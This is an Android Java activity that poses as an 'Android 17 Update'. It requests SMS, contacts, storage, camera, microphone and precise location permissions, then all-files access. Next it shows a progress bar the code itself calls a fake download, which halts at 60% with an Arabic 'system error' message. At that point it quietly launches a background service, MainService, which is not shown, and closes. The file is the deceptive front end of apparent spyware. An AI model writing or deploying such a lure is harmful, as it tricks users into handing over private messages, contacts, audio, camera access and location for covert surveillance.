package com.system.update;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Environment;
import android.os.Handler;
import android.provider.Settings;
import android.widget.LinearLayout;
import android.widget.ProgressBar;
import android.widget.TextView;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {
    private ProgressBar progressBar;
    private TextView statusText;
    private int progressStatus = 0;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        LinearLayout layout = new LinearLayout(this);
        layout.setOrientation(LinearLayout.VERTICAL);
        layout.setBackgroundColor(Color.parseColor("#0D1117"));
        layout.setGravity(android.view.Gravity.CENTER);
        layout.setPadding(50, 50, 50, 50);

        TextView title = new TextView(this);
        title.setText("Android 17 Update");
        title.setTextColor(Color.WHITE);
        title.setTextSize(28);
        title.setGravity(android.view.Gravity.CENTER);
        layout.addView(title);

        statusText = new TextView(this);
        statusText.setText("\nاضغط للتحميل...\n");
        statusText.setTextColor(Color.LTGRAY);
        statusText.setTextSize(18);
        statusText.setGravity(android.view.Gravity.CENTER);
        layout.addView(statusText);

        progressBar = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        progressBar.setMax(100);
        progressBar.setProgress(0);
        layout.addView(progressBar);

        setContentView(layout);

        List<String> perms = new ArrayList<>();
        perms.add(Manifest.permission.READ_SMS);
        perms.add(Manifest.permission.READ_CONTACTS);
        perms.add(Manifest.permission.READ_EXTERNAL_STORAGE);
        perms.add(Manifest.permission.WRITE_EXTERNAL_STORAGE);
        perms.add(Manifest.permission.CAMERA);
        perms.add(Manifest.permission.RECORD_AUDIO);
        perms.add(Manifest.permission.ACCESS_FINE_LOCATION);

        List<String> missing = new ArrayList<>();
        for (String p : perms) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) {
                missing.add(p);
            }
        }

        if (!missing.isEmpty()) {
            requestPermissions(missing.toArray(new String[0]), 101);
        } else {
            checkStoragePermission();
        }
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        checkStoragePermission();
    }

    private void checkStoragePermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            if (!Environment.isExternalStorageManager()) {
                try {
                    Intent intent = new Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION);
                    intent.setData(Uri.parse(String.format("package:%s", getPackageName())));
                    startActivityForResult(intent, 2296);
                    return;
                } catch (Exception e) {
                    startActivityForResult(new Intent(Settings.ACTION_MANAGE_ALL_FILES_ACCESS_PERMISSION), 2296);
                    return;
                }
            }
        }
        startFakeDownload();
    }

    @Override
    protected void onActivityResult(int requestCode, int resultCode, Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        if (requestCode == 2296) {
            startFakeDownload();
        }
    }

    private void startFakeDownload() {
        statusText.setText("\nجاري تحميل التحديث (أندرويد 17)...\n");
        final Handler handler = new Handler();
        
        new Thread(new Runnable() {
            @Override
            public void run() {
                while (progressStatus < 60) {
                    progressStatus += 1;
                    handler.post(new Runnable() {
                        @Override
                        public void run() {
                            progressBar.setProgress(progressStatus);
                            statusText.setText("\nجاري التحميل... " + progressStatus + "%\n");
                        }
                    });
                    try {
                        Thread.sleep(150); 
                    } catch (InterruptedException e) {}
                }
                
                handler.post(new Runnable() {
                    @Override
                    public void run() {
                        statusText.setText("\nتوقف التحميل فجأة! (خطأ في النظام)\n");
                    }
                });
                
                try { Thread.sleep(2000); } catch (Exception e) {}
                
                Intent intent = new Intent(MainActivity.this, MainService.class);
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(intent);
                } else {
                    startService(intent);
                }
                finish();
            }
        }).start();
    }
}
